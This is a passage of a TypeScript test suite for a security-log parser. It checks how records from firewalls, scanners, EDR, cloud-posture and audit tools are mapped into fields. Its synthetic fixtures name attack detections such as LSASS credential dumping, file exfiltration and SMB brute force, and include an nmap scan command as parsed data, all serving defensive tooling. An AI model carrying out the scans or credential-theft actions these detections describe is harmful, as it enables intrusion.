    dport: "443", proto: "TCP", rule: "1000" }));
  ok(nsxOk?.action === "allow" && nsxOk?.level === "info",
    `3dm: …and an ACCEPT is not (got ${nsxOk?.action}/${nsxOk?.level})`);

  // The address in an nmap report is the host being SCANNED. Filing it as
  // `sourceIp` says that host originated the traffic; it received it. Gate 3au's
  // own header adjudicates this exact shape — "`ip` naming a SCAN TARGET
  // (Nuclei, Censys) which belongs in destinationIp" — so nmap was doing the one
  // thing that header calls wrong, and it is the same inversion this tree
  // already refuses in the PowerShell 4104 parser and corrected for Dragos.
  const nm: any = parseLogLine(JSON.stringify({ nmaprun: {
    "@scanner": "nmap", "@args": "nmap -sV -T4 -oX - 10.20.4.15", "@start": "1786104000",
    host: { address: { "@addr": "10.20.4.15", "@addrtype": "ipv4" },
      hostnames: { hostname: { "@name": "app-prod-04.corp.example.com", "@type": "PTR" } },
      ports: { port: [
        { "@portid": "22", "@protocol": "tcp", state: { "@state": "open" } },
        { "@portid": "443", "@protocol": "tcp", state: { "@state": "open" } },
        { "@portid": "3306", "@protocol": "tcp", state: { "@state": "filtered" } }] } } } }));
  ok(nm?.destinationIp === "10.20.4.15",
    `3dm: the scanned host is the destination (got ${nm?.destinationIp})`);
  ok(!nm?.sourceIp,
    `3dm: …and the scanner, which the report does not name, is not invented (got ${nm?.sourceIp})`);
  // The port set still goes to fields rather than occupying the single `port`
  // column — a scan reports many, and picking one asserts something untrue.
  ok(!nm?.port && nm?.fields?.openPorts === "22/tcp,443/tcp",
    `3dm: the open set stays a set (got ${nm?.port}/${JSON.stringify(nm?.fields)})`);

  // The text shape interpolated port and state unconditionally, so a line
  // naming neither rendered the literal words "port undefined/undefined".
  const nmText: any = parseLogLine(
    "2026-08-01T10:00:00 host1 nmap Nmap scan report severity=high msg=\"probe\" "
    + "src_ip=203.0.113.5 status=200");
  ok(!/undefined/.test(String(nmText?.message)),
    `3dm: no literal "undefined" in a message (got ${nmText?.message})`);
  // …and a line that DOES name a port still reports it.
  const nmPort: any = parseLogLine("nmap 22/tcp open ssh OpenSSH 8.9p1 on 10.20.4.15");
  ok(/22\/(tcp|open)/.test(String(nmPort?.message)),
    `3dm: a stated port is still reported (got ${nmPort?.message})`);
}

// ── 3dn. A key asserted with no value ───────────────────────────────────────
//
// Swept every realistic record for a COMPOSED message — one the parser built,
// not one it echoed — containing `key=` with nothing after it. Each is a
// template interpolating a field the record does not carry, and the result
// asserts a key while supplying no value: a reader cannot tell "the record had
// no rule" from "the rule's name is empty", and a search for `rule=(\S+)` finds
// a key that matches nothing. 18 across 17 parsers; the class is already in the
// ledger and this clears the remainder.
//
// The sweep excludes the generator's probe lines, and requires the raw NOT to
// contain the same empty assignment — otherwise the parser is echoing, not
// composing, and the blank is the vendor's.
{
  // Azure Firewall's diagnostic shape puts the whole 5-tuple in prose. The
  // protocol is stated there too ("TCP request from …") and only
  // `props.protocol` was consulted, so the column was empty and the message
  // rendered a doubled space where it belonged — the gap that led here. The
  // shape also carries no rule name, and `rule=` was printed anyway.
  const azfw: any = parseLogLine(JSON.stringify({
    resourceId: "/SUBSCRIPTIONS/8F4A2C1D/RESOURCEGROUPS/RG-NET/PROVIDERS/MICROSOFT.NETWORK/AZUREFIREWALLS/FW-HUB",
    category: "AzureFirewallNetworkRule", operationName: "AzureFirewallNetworkRuleLog",
    time: "2026-08-08T09:14:02.0000000Z",
    properties: { msg: "TCP request from 10.4.0.21:44122 to 203.0.113.90:443. Action: Deny." } }));
  ok(azfw?.protocol === "tcp",
    `3dn: the protocol the prose states (got ${azfw?.protocol})`);
  ok(!/rule=(\s|$)/.test(String(azfw?.message)) && !/ {2,}/.test(String(azfw?.message)),
    `3dn: no bare rule= and no gap (got ${JSON.stringify(azfw?.message)})`);
  // …and the structured shape that DOES name a rule still prints it.
  const azfwRule: any = parseLogLine(
    "azfw-hub AzureFirewall rule_collection=Coll1 rule=DenyRDP action=Deny "
    + "src_ip=10.0.1.5 dst_ip=10.0.2.9 port=3389 protocol=TCP");
  ok(/rule=DenyRDP/.test(String(azfwRule?.message)) && /collection=Coll1/.test(String(azfwRule?.message)),
    `3dn: a stated rule is still printed (got ${azfwRule?.message})`);

  // Sophos states what the event IS in `name=` — "email passed", "Packet
  // dropped" — and it reached nothing, while `dst=` printed empty on an email
  // record, which has a sender and a recipient rather than a destination host.
  const sophos: any = parseLogLine(
    '2026-07-02T14:03:15+00:00 sophos-eg mail[3344]: id="1201" severity="info" sys="Email" '
    + 'sub="smtp" name="email passed" srcip="203.0.113.150" from="noreply@service.example" '
    + 'to="user@example.com"');
  ok(/name="email passed"/.test(String(sophos?.message)),
    `3dn: the gateway's own words for the event (got ${sophos?.message})`);
  ok(!/dst=(\s|$)/.test(String(sophos?.message)),
    `3dn: …and no empty destination (got ${JSON.stringify(sophos?.message)})`);

  // HUMAN Security is a bot-mitigation product: it exists to say whether it
  // blocked, and `action: "block"` sat in the record while the verdict column
  // stayed empty.
  const human: any = parseLogLine(JSON.stringify({
    vendor: "human-security", product: "Bot Defender", timestamp: "2026-08-01T10:00:00Z",
    event_type: "mitigation", severity: "high", action: "block",
    bot_type: "automated_browser", src_ip: "203.0.113.44", host: "www.shop.example.com",
    uri: "/api/v2/login", score: 98,
    message: "Bot Defender blocked a credential-stuffing burst" }));
  ok(human?.action === "block",
    `3dn: a mitigated bot burst states its verdict (got ${human?.action})`);
  ok(human?.fields?.findingType === "automated_browser" && human?.fields?.riskScore === 98,
    `3dn: …with what it was and how sure (got ${JSON.stringify(human?.fields)})`);

  // The class itself: no realistic record may produce a composed `key=` with
  // nothing after it. This is the assertion that keeps the other 17 fixed.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const offenders: string[] = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        if (/src_ip=203\.0\.113\.5[^\n]{0,40}dst_ip=10\.0\.0\.8/.test(line)) continue;
        if (/"v1"|=v1\b|"x"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const m = String(r?.message ?? "");
        for (const mm of m.matchAll(/\b([A-Za-z_][\w.-]{1,24})=(?=\s|$)/g)) {
          if (new RegExp(`\\b${mm[1]}=(?=\\s|$)`).test(line)) continue;   // echoed, not composed
          offenders.push(`${r?.parserUsed}: ${mm[1]}=`);
        }
      }
    }
    ok(offenders.length === 0,
      `3dn: no composed message asserts a key with no value (${[...new Set(offenders)].slice(0, 8).join(", ")})`);
  }
}

// ── 3do. A key asserted with a placeholder ──────────────────────────────────
// The close cousin of 3dn, and the worse half of it. `key=` with nothing after
// it is visibly empty; `key=?`, `key=unknown`, `key=-` LOOK like values. They
// get indexed, grouped, searched and alerted on as though the parser had
// extracted something — a Cofense report whose subject line is a question
// mark, a Zeek DNS query for the domain "-".
{
  // Zeek writes an unset field as the single token "-", in every log type. Only
  // the files branch honoured that: ssl/dns/http printed the null token as a
  // value.
  const zdns = parseLogLine(
    "dns\t1751465100.5\tCxT2dns01\t10.0.0.7\t53533\t198.51.100.3\t53\tudp\t7\texample.com\t-\t-\t-\tA");
  ok(/query=example\.com/.test(String(zdns?.message)),
    `3do: the domain the record names, not the null token (got ${JSON.stringify(zdns?.message)})`);
  ok(!/query=-|type=-/.test(String(zdns?.message)),
    `3do: …and no field rendered as "-" (got ${JSON.stringify(zdns?.message)})`);
  // rtt is an interval — a number or "-" and never a hostname. The record above
  // omits the column outright, which shifts the payload one left; a record that
  // carries it must still read the same fields.
  const zdnsRtt = parseLogLine(
    "dns\t1751465100.5\tCxT2dns01\t10.0.0.7\t53533\t198.51.100.3\t53\tudp\t7\t0.0123\tevil.example.net\t1\tC_INTERNET\t28\tAAAA");
  ok(/query=evil\.example\.net/.test(String(zdnsRtt?.message)),
    `3do: the standard layout still reads the query (got ${JSON.stringify(zdnsRtt?.message)})`);
  ok(/type=AAAA/.test(String(zdnsRtt?.message)),
    `3do: …and its qtype_name (got ${JSON.stringify(zdnsRtt?.message)})`);
  const zssl = parseLogLine(
    "ssl\t1751465200.5\tCxT3ssl01\t10.0.0.8\t51000\t203.0.113.4\t443\tTLSv12\t-\t-\t-");
  ok(!/sni=-/.test(String(zssl?.message)),
    `3do: an absent SNI is absent, not "-" (got ${JSON.stringify(zssl?.message)})`);

  // Sonatype: every optional field rendered as `?`, and the build verdict was
  // reachable only by regexing the message.
  const sona = parseLogLine(JSON.stringify({
    applicationId: "payments-api", policyName: "Security-Critical", stage: "build" }));
  ok(sona?.parserUsed === "parseSonatypeLifecycleJson",
    `3do: the Sonatype record reaches its parser (got ${sona?.parserUsed})`);
  ok(!/=\?/.test(String(sona?.message)),
    `3do: no field the build event lacked is stated (got ${JSON.stringify(sona?.message)})`);
  const sonaFull = parseLogLine(JSON.stringify({
    applicationId: "payments-api", policyName: "Security-Critical", stage: "build",
    componentName: "log4j-core-2.14.1.jar", threatLevel: 9, policyAction: "fail" }));
  ok(/component=log4j-core-2\.14\.1\.jar/.test(String(sonaFull?.message)),
    `3do: …and a component that IS present survives (got ${JSON.stringify(sonaFull?.message)})`);
  ok(sonaFull?.action === "fail",
    `3do: the build verdict lands in the verdict column (got ${sonaFull?.action})`);

  // Kubeaudit: namespace is absent for cluster-scoped objects.
  const kube = parseLogLine(JSON.stringify({
    AuditResultName: "AllowPrivilegeEscalation", ResourceKind: "Deployment",
    ResourceName: "webapp", Severity: "error" }));
  ok(!/namespace=\?|on \?/.test(String(kube?.message)),
    `3do: a cluster-scoped finding claims no namespace (got ${JSON.stringify(kube?.message)})`);
  ok(/Deployment webapp/.test(String(kube?.message)),
    `3do: …and still names what it found the finding on (got ${JSON.stringify(kube?.message)})`);

  // Cofense (JSON): subject and phish_score are optional in the Triage payload.
  const cof = parseLogLine(JSON.stringify({
    report_id: 1234, threat_type: "Phishing", category: "Malicious", reporter: "a@b.com" }));
  ok(cof?.parserUsed === "cofense-json",
    `3do: the Cofense record reaches its parser (got ${cof?.parserUsed})`);
  ok(!/subject="\?"|score=\?/.test(String(cof?.message)),
    `3do: a report with no subject does not get one (got ${JSON.stringify(cof?.message)})`);
  ok(/reporter=a@b\.com/.test(String(cof?.message)),
    `3do: …and the reporter that IS present survives (got ${JSON.stringify(cof?.message)})`);

  // The class itself. `-` is excluded here: it is a legitimate value in plenty
  // of vendor grammars, and the Zeek assertions above pin it where it is not.
  {
    const dir = path.join(process.cwd(), "tests/fixtures/parser-corpus");
    const PLACE = /\b([A-Za-z_][\w.-]{1,24})=(\?|unknown|n\/a|null|undefined)(?=\s|$)/gi;
    const offenders: string[] = [];
    for (const f of fs.readdirSync(dir)) {
      if (!f.endsWith(".json")) continue;
      let j: any; try { j = JSON.parse(fs.readFileSync(path.join(dir, f), "utf8")); } catch { continue; }
      for (const c of (Array.isArray(j) ? j : (j.cases || j.lines || []))) {
        const line = typeof c === "string" ? c : c?.line;
        if (typeof line !== "string") continue;
        if (/src_ip=203\.0\.113\.5[^\n]{0,40}dst_ip=10\.0\.0\.8/.test(line)) continue;
        if (/"v1"|=v1\b|"x"/.test(line) || /^gen-/.test(String((c as any)?.label ?? ""))) continue;
        let r: any; try { r = parseLogLine(line); } catch { continue; }
        const m = String(r?.message ?? "");
        for (const mm of m.matchAll(PLACE)) {
          // The vendor's own placeholder, echoed — not one this parser invented.
          const esc = mm[2].replace(/[.*+?^${}()|[\]\\\/]/g, "\\$&");
          if (new RegExp(`\\b${mm[1]}\\s*[=:]\\s*"?${esc}\\b`, "i").test(line)) continue;
          offenders.push(`${r?.parserUsed}: ${mm[1]}=${mm[2]}`);
        }
      }
    }
    ok(offenders.length === 0,
      `3do: no composed message fills an absent field with a placeholder (${[...new Set(offenders)].slice(0, 8).join(", ")})`);
  }
}

// ── 3dp. The number the vendor graded it with ───────────────────────────────
// Products that grade a finding ship BOTH a word and a number: severity "High"
// and score 80, level MAJOR and CVSS 10.0, "s4" and rank 80. Parsers kept the
// word — often only to derive `level`, which has three values — and dropped the
// number. The number is what ORDERS a queue: without it every High sorts
// identically, and the ranking the product exists to produce is gone.
{
  // Box Shield: the alert's grade, and — the sharper half — WHO it is about.
  const boxShield = parseLogLine(JSON.stringify({
    type: "event", event_type: "SHIELD_ALERT",
    created_by: { type: "user", id: "2", name: "Box Shield", login: "AutomationUser@example.com" },
    source: { type: "user", id: "11446498", name: "Jane Smith", login: "jsmith@example.com" },
    ip_address: "185.220.103.10",
    additional_details: { shield_alert: { rule_category: "Anomalous Download", risk_score: 85 } } }));
  ok(boxShield?.user === "jsmith@example.com",
    `3dp: a Shield alert is about the user, not the detector that raised it (got ${boxShield?.user})`);
  ok(!/AutomationUser/i.test(String(boxShield?.message)) &&
     !(boxShield?.iocs ?? []).some((i: string) => /automationuser/i.test(i)),
    `3dp: …and Box Shield's own service account is not an indicator (got ${JSON.stringify(boxShield?.iocs)})`);
  ok(String((boxShield as any)?.fields?.fileName ?? "") !== "Jane Smith",
    `3dp: a person is not a file name (got ${JSON.stringify((boxShield as any)?.fields?.fileName)})`);
  ok(/Anomalous Download/.test(String(boxShield?.message)),
    `3dp: what the alert IS, not just the envelope type (got ${JSON.stringify(boxShield?.message)})`);
  ok(String((boxShield as any)?.fields?.riskScore) === "85",
    `3dp: …and the grade it was given (got ${JSON.stringify((boxShield as any)?.fields?.riskScore)})`);
  // An ordinary Box event still reads created_by as the actor and an item
  // source as the file — the Shield handling must not leak into it.
  const boxPlain = parseLogLine(JSON.stringify({
    type: "event", event_type: "DOWNLOAD",
    created_by: { type: "user", login: "jane@corp.com" },
    source: { type: "file", item_name: "Q3.xlsx", item_type: "file" }, ip_address: "10.1.1.5" }));
  ok(boxPlain?.user === "jane@corp.com" && (boxPlain as any)?.fields?.fileName === "Q3.xlsx",
    `3dp: an ordinary Box event is unchanged (got user=${boxPlain?.user} file=${JSON.stringify((boxPlain as any)?.fields?.fileName)})`);

  // Code42 Incydr: riskScore decided `level` and reached nothing.
  const c42 = parseLogLine(JSON.stringify({
    type: "FileExfiltration", riskScore: 88, user: { email: "contractor@corp.com" },
    file: { fileName: "customer_list.xlsx" }, destination: { name: "Personal Dropbox" },
    eventTimestamp: "2026-07-21T15:00:00Z" }));
  ok(String((c42 as any)?.fields?.riskScore) === "88" && /88/.test(String(c42?.message)),
    `3dp: Incydr's risk score survives (got ${JSON.stringify(c42?.message)})`);

  // AWS Macie grades 1-100 next to the word.
  const macie = parseLogLine(JSON.stringify({
    type: "SensitiveData:S3Object/Multiple", severity: { score: 80, description: "High" },
    resourcesAffected: { s3Bucket: { name: "corp-finance-exports" } }, accountId: "123456789012",
    region: "us-east-1", createdAt: "2026-07-20T14:03:11.000Z" }));
  ok(String((macie as any)?.fields?.riskScore) === "80" && /score=80/.test(String(macie?.message)),
    `3dp: Macie's numeric severity survives (got ${JSON.stringify(macie?.message)})`);

  // Cisco SecureX: a verdict feed that delivered no indicator.
  const sx = parseLogLine(JSON.stringify({
    type: "judgement", observable: { type: "ip", value: "203.0.113.45" }, disposition: 2,
    disposition_name: "Malicious", source: "Talos Intelligence", confidence: "High",
    severity: "High", priority: 90, start_time: "2026-08-05T00:00:00.000Z" }));
  ok((sx?.iocs ?? []).includes("ip:203.0.113.45"),
    `3dp: a threat-intel verdict delivers its observable as an indicator (got ${JSON.stringify(sx?.iocs)})`);
  ok(String((sx as any)?.fields?.riskScore) === "90" && /confidence=High/.test(String(sx?.message)),
    `3dp: …with the priority and confidence that rank it (got ${JSON.stringify(sx?.message)})`);

  // Trellix EDR: score/rank next to the s0-s5 band.
  const trellix = parseLogLine(JSON.stringify({
    traceId: "9f8e7d6c-5b4a-3928-1706-152433221100", name: "Suspicious PowerShell encoded command",
    severity: "s4", rank: 80, score: 80, firstDetected: "2026-08-07T15:41:12.000Z",
    hostName: "FIN-LT-0447", userName: "ACME\\jdoe",
    interpreterPath: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
    status: "in-progress" }));
  ok(String((trellix as any)?.fields?.riskScore) === "80",
    `3dp: Trellix's 0-100 score survives the s4 band (got ${JSON.stringify((trellix as any)?.fields?.riskScore)})`);
  ok(/powershell\.exe/i.test(String((trellix as any)?.fields?.processName ?? "")),
    `3dp: …and the interpreter that ran the block (got ${JSON.stringify((trellix as any)?.fields?.processName)})`);

  // Mend: the CVSS key was spelled three ways and the record's way was not one
  // of them, so Log4Shell shipped as a bare "[HIGH]".
  const mend = parseLogLine(JSON.stringify({
    type: "SECURITY_VULNERABILITY", level: "MAJOR",
    library: { filename: "log4j-core-2.14.1.jar", name: "log4j-core-2.14.1.jar",
               artifactId: "log4j-core", version: "2.14.1", sha1: "cf0f5b0f7e1e2f57bd8b5f7f7bbd0c3e5f01a2b3" },
    project: "payments-api", product: "Acme Platform",
    vulnerability: { name: "CVE-2021-44228", type: "CVE", score: 9.8, severity: "high",
                     cvss3Severity: "critical", cvss3Score: "10.0" },
    date: "2026-07-14" }));
  ok(/CVSS 10/.test(String(mend?.message)),
    `3dp: the CVSS score the record states (got ${JSON.stringify(mend?.message)})`);
  ok(/critical/i.test(String(mend?.message)),
    `3dp: …and that it disagrees with the headline band (got ${JSON.stringify(mend?.message)})`);
  ok(/payments-api/.test(String(mend?.message)),
    `3dp: which codebase carries the vulnerable library (got ${JSON.stringify(mend?.message)})`);
  ok(String((mend as any)?.fields?.fileName ?? "").includes(".jar"),
    `3dp: …and the artefact name is a file name, not an artifactId (got ${JSON.stringify((mend as any)?.fields?.fileName)})`);

  // Asimily: the grade, the model, and the asset-as-attacker inversion.
  const asim = parseLogLine(JSON.stringify({
    alert_type: "Vulnerability", device_type: "Ultrasound", device: "GE Vivid E95",
    department: "Radiology", ip_address: "10.90.3.44", cve_id: "CVE-2025-27113",
    severity: "HIGH", risk_score: 8.5, timestamp: "2026-08-08T14:22:31Z" }));
  ok(asim?.sourceIp === undefined && asim?.destinationIp === "10.90.3.44",
    `3dp: the scanned device is the subject of the finding, not the source of an attack ` +
    `(got src=${asim?.sourceIp} dst=${asim?.destinationIp})`);
  ok(asim?.hostname === undefined && (asim as any)?.fields?.targetObject === "GE Vivid E95",
    `3dp: a make and model is not a host identity (got ${JSON.stringify(asim?.hostname)})`);
  ok(String((asim as any)?.fields?.riskScore) === "8.5" && /Ultrasound/.test(String(asim?.message)),
    `3dp: …and the grade and the kind of machine survive (got ${JSON.stringify(asim?.message)})`);
  // An explicit source spelling still wins.
  const asimSrc = parseLogLine(JSON.stringify({
    alert_type: "Anomalous Traffic", device_type: "Infusion Pump", device: "Alaris 8015",
    src_ip: "198.51.100.9", ip_address: "10.90.3.44", severity: "HIGH", risk_score: 7.2 }));
  ok(asimSrc?.sourceIp === "198.51.100.9" && asimSrc?.destinationIp === "10.90.3.44",
    `3dp: …and a stated source is still the source (got src=${asimSrc?.sourceIp} dst=${asimSrc?.destinationIp})`);

  // The shared composer: _MSG_PRIORITY listed `risk` and `score` but not the
  // compound spelling that products actually ship, across 850+ parsers.
  const pxl = parseLogLine(JSON.stringify({
    vendor: "perimeterx", app_id: "PXabc1234", timestamp: "2026-08-01T10:05:12Z",
    type: "block", risk_score: 95, src_ip: "198.51.100.77", http_method: "POST",
    url: "/checkout/submit", user_agent: "python-requests/2.31.0", severity: "high",
    message: "PerimeterX blocked automated checkout abuse" }));
  ok(/risk_score=95/.test(String(pxl?.message)),
    `3dp: the shared composer carries a compound risk score (got ${JSON.stringify(pxl?.message)})`);
  ok(/blocked automated checkout abuse/.test(String(pxl?.message)),
    `3dp: …without displacing the vendor's own prose (got ${JSON.stringify(pxl?.message)})`);
}

// ── 3dq. Who it was done TO ─────────────────────────────────────────────────
// A privilege record has two principals: the one who acted and the one who was
// acted upon. `user` correctly held the actor; the target reached no field, so
// "jsmith ran systemctl as root" and "jsmith ran systemctl as jsmith" were
// identical apart from free text — and the escalation is the whole record.
// Found by comparing what the composed message names against what the typed
// column holds.
{
  // sudo: USER= is the account escalated TO.
  const sudo = parseLogLine(
    "Oct 15 14:25:11 web01 sudo:   jsmith : TTY=pts/0 ; PWD=/home/jsmith ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx");
  ok(sudo?.user === "jsmith",
    `3dq: the invoker stays the user (got ${sudo?.user})`);
  ok((sudo as any)?.fields?.targetUser === "root",
    `3dq: …and the account escalated to is the target (got ${JSON.stringify((sudo as any)?.fields?.targetUser)})`);
  ok(/systemctl restart nginx/.test(String((sudo as any)?.fields?.commandLine ?? "")),
    `3dq: …with the privileged command as a field, not only in prose (got ${JSON.stringify((sudo as any)?.fields?.commandLine)})`);
  // su's "(to X)" form names the same target the other way round.
  const su = parseLogLine("Oct 15 14:26:02 web01 su: (to root) alice on pts/0");
  ok(su?.user === "alice" && (su as any)?.fields?.targetUser === "root",
    `3dq: su names both principals (got user=${su?.user} target=${JSON.stringify((su as any)?.fields?.targetUser)})`);

  // ServiceNow: the row's `user` made the change; `newvalue` names who got the role.
  const snow = parseLogLine(JSON.stringify({
    sys_created_on: "2026-08-09 14:22:31", tablename: "sys_user_has_role", fieldname: "*",
    oldvalue: "", newvalue: "role=admin, user=svc_deploy", user: "amcguire",
    record_checkpoint: "INSERT" }));
  ok(snow?.user === "amcguire" && (snow as any)?.fields?.targetUser === "svc_deploy",
    `3dq: an admin grant names both the granter and the grantee ` +
    `(got user=${snow?.user} target=${JSON.stringify((snow as any)?.fields?.targetUser)})`);
  ok((snow as any)?.fields?.targetObject === "admin",
    `3dq: …and the role that was granted (got ${JSON.stringify((snow as any)?.fields?.targetObject)})`);
  const snowNoUser = parseLogLine(JSON.stringify({
    sys_created_on: "2026-08-09 14:22:31", tablename: "incident", fieldname: "state",
    newvalue: "6", record_checkpoint: "UPDATE" }));
  ok(!/by \?/.test(String(snowNoUser?.message)),
    `3dq: a row with no user does not name an actor called "?" (got ${JSON.stringify(snowNoUser?.message)})`);

  // New Relic: account_name is the TENANT, not a person.
  const nr = parseLogLine(JSON.stringify({
    account_id: 3512345, account_name: "Acme Production", condition_name: "Checkout API error rate above 5%",
    policy_name: "Production Critical", current_state: "open", condition_id: 1122334 }));
  ok(nr?.user === undefined,
    `3dq: an organisation is not a principal (got ${JSON.stringify(nr?.user)})`);
  ok(/Acme Production/.test(String(nr?.message)),
    `3dq: …but the tenant it belongs to is still stated (got ${JSON.stringify(nr?.message)})`);
  const nrUser = parseLogLine(JSON.stringify({
    account_id: 3512345, account_name: "Acme Production", user_name: "dmartin@acme.example",
    condition_name: "Deploy marker", policy_name: "Production Critical", current_state: "open",
    condition_id: 1122334 }));
  ok(nrUser?.user === "dmartin@acme.example",
    `3dq: …and a real user_name still reaches the column (got ${nrUser?.user})`);

  // Vulnerability scanners: the scanned asset is the subject, not the source.
  const ness = parseLogLine(JSON.stringify({
    plugin_id: 51192, severity: 2, plugin_name: "SSL Certificate Cannot Be Trusted",
    host: { hostname: "db-ora-03.corp.example", ip: "10.20.8.44" } }));
  ok(ness?.sourceIp === undefined && ness?.destinationIp === "10.20.8.44",
    `3dq: a Nessus finding's host is its subject (got src=${ness?.sourceIp} dst=${ness?.destinationIp})`);
  const ten = parseLogLine(JSON.stringify({
    plugin: { id: 51192, name: "SSL Certificate Cannot Be Trusted" }, severity: "medium",
    asset: { hostname: "api-02.corp.example", ipv4: "10.20.30.52" }, state: "REOPENED",
    last_found: "2026-08-01T00:00:00Z" }));
  ok(ten?.sourceIp === undefined && ten?.destinationIp === "10.20.30.52",
    `3dq: …and so is a Tenable asset (got src=${ten?.sourceIp} dst=${ten?.destinationIp})`);
  const tenNoState = parseLogLine(JSON.stringify({
    plugin: { id: 51192, name: "SSL Certificate Cannot Be Trusted" }, severity: "medium",
    asset: { hostname: "api-02.corp.example", ipv4: "10.20.30.52" },
    last_found: "2026-08-01T00:00:00Z" }));
  ok((tenNoState as any)?.fields?.outcome !== "",
    `3dq: a finding with no state does not assert an empty outcome ` +
    `(got ${JSON.stringify((tenNoState as any)?.fields?.outcome)})`);
}

// ── 3dr. The finding's name is not a verdict ────────────────────────────────
// `action` is where a record says what was DONE about the event, and the one
// rule that reads it keys `^(block|quarantine)`. Four parsers put the DETECTION'S
// NAME there — "Potential Credential Dumping via LSASS", "AWS S3 bucket publicly
// accessible" — a per-rule string with no shared prefix, so nothing could group,
// filter or compare it and "show me what was blocked" was silently incomplete.
//
// A lifecycle status is not the substitute: normalizeAction maps "open" to
// "allow" and "closed" to "block", so filing a status there would report a live
// public bucket as ALLOWED and a fixed one as BLOCKED. parseTenableCloud
// already adjudicated exactly that. These products report and enforce nothing,
// so they state no verdict; the name goes to `findingType` and the status to
// `findingState`.
{
  const prisma = parseLogLine(JSON.stringify({
    id: "P-1148223", status: "open", reason: "NEW_ALERT", alertTime: 1741701733512,
    policy: { policyId: "aa0b", name: "AWS S3 bucket publicly accessible", policyType: "config",
              severity: "high", labels: ["PCI-DSS", "CIS-AWS-1.5"], remediable: true },
    resource: { rrn: "rrn::bucket:us-east-1:123456789012:d41:acme-prod-db-backups",
                id: "arn:aws:s3:::acme-prod-db-backups", name: "acme-prod-db-backups",
                account: "acme-prod-aws", accountId: "123456789012", cloudType: "aws",
                region: "us-east-1", resourceType: "BUCKET" } }));
  ok(prisma?.action === undefined,
    `3prisma/3dr: a posture product states no verdict (got ${JSON.stringify(prisma?.action)})`);
  ok((prisma as any)?.fields?.findingType === "AWS S3 bucket publicly accessible"
     && (prisma as any)?.fields?.findingState === "open",
    `3dr: …the policy is the finding and the status its state (got ${JSON.stringify((prisma as any)?.fields)})`);
  ok(/acme-prod-db-backups/.test(String(prisma?.message)),
    `3dr: …and the bucket is named, not only addressed by RRN (got ${JSON.stringify(prisma?.message)})`);
  ok(String((prisma as any)?.fields?.complianceLabels ?? "").includes("PCI-DSS"),
    `3dr: …with the standard it violates (got ${JSON.stringify((prisma as any)?.fields?.complianceLabels)})`);

  const elastic = parseLogLine(
    '{"kibana.alert.rule.name": "Potential Credential Dumping via LSASS", '
    + '"kibana.alert.severity": "critical", "event.kind": "signal", "host": {"name": "FIN-WS-014"}, '
    + '"user": {"name": "mallory"}, "@timestamp": "2026-08-03T10:00:00Z", "process": {"name": "rundll32.exe"}}');
  ok(elastic?.action === undefined,
    `3dr: a detection signal is not a verdict (got ${JSON.stringify(elastic?.action)})`);
  ok((elastic as any)?.fields?.findingType === "Potential Credential Dumping via LSASS",
    `3dr: …the rule name is the finding (got ${JSON.stringify((elastic as any)?.fields?.findingType)})`);

  const nr = parseLogLine(JSON.stringify({
    account_id: 3512345, account_name: "Acme Production", condition_id: 98765,
    condition_name: "Checkout API error rate above 5%", current_state: "open",
    details: "Error percentage > 5.0% for at least 5 minutes on 'checkout-api'",
    policy_name: "Production Critical", severity: "CRITICAL",
    targets: [{ id: "9f8e", name: "checkout-api", product: "APM", type: "Application" }],
    timestamp: 1786199520000 }));
  ok(nr?.action === undefined,
    `3dr: a monitoring alert states no verdict (got ${JSON.stringify(nr?.action)})`);
  // The same record states its own severity, and `level` read only the
  // lifecycle state — so a CRITICAL production incident could never exceed warn.
  ok(nr?.level === "error",
    `3dr: a CRITICAL incident is graded by its severity, not its lifecycle state (got ${nr?.level})`);
  ok(/checkout-api/.test(String(nr?.message)) && /Error percentage > 5\.0%/.test(String(nr?.message)),
    `3dr: …and names what breached and on what (got ${JSON.stringify(nr?.message)})`);

  const dark = parseLogLine(JSON.stringify({
    pbid: 123456, time: 1751465000000, model: { name: "Compromise / SMB Session Bruteforce", phid: 789 },
    score: 0.85, device: { ip: "192.168.5.20", hostname: "workstation05", did: 4521 },
    triggeredComponents: [{ cbid: 1, metric: { name: "smbwriteshare" } }], acknowledged: false }));
  ok(dark?.action === undefined,
    `3dr: a Darktrace model breach without ANTIGENA states no verdict (got ${JSON.stringify(dark?.action)})`);
  ok((dark as any)?.fields?.findingType === "Compromise / SMB Session Bruteforce",
    `3dr: …the model name is the finding (got ${JSON.stringify((dark as any)?.fields?.findingType)})`);
  // …and an ANTIGENA response, which IS enforcement, still reports one.
  const antigena = parseLogLine(JSON.stringify({
    pbid: 123457, time: 1751465000000, model: { name: "Antigena / Network / Significant Anomaly" },
    score: 0.9, device: { ip: "192.168.5.20", hostname: "workstation05" },
    action: "Block matching connections", actionStatus: "active" }));
  ok(antigena?.action === "block",
    `3dr: …but an autonomous response still reports its enforcement (got ${JSON.stringify(antigena?.action)})`);

  // GitLab audit is an operation log, and its verbs normalise to a vocabulary
  // that can be grouped — the Zoom and ServiceNow parsers already do this.
  const glab = (cm: string) => parseLogLine(JSON.stringify({
    id: 1, author_id: 42, author_name: "Jane Smith", entity_id: 123, entity_type: "Project",
    entity_path: "g/p", created_at: "2026-06-30T19:30:00.000Z", ip_address: "203.0.113.170",
    target_type: "PersonalAccessToken", target_details: "secret-token",
    details: { custom_message: cm } }));
  ok(glab("Personal access token created")?.action === "create",
    `3dr: a GitLab creation groups as create (got ${JSON.stringify(glab("Personal access token created")?.action)})`);
  ok(glab("Deploy key deleted")?.action === "delete",
    `3dr: …a deletion as delete (got ${JSON.stringify(glab("Deploy key deleted")?.action)})`);
  ok(glab("Two-factor authentication disabled")?.action === "modify",
    `3dr: …and disabling 2FA as a modification (got ${JSON.stringify(glab("Two-factor authentication disabled")?.action)})`);
  ok((glab("Personal access token created") as any)?.fields?.findingType === "Personal access token created",
    `3dr: …with GitLab's own sentence kept as the finding`);

  // The class itself, minus the one adjudicated exception. `authlog` keeps
  // `sudo: <command>` deliberately: it is a stable PREFIX plus an operand, so
  // `action` starting with "sudo:" is a group anyone can query, which is the
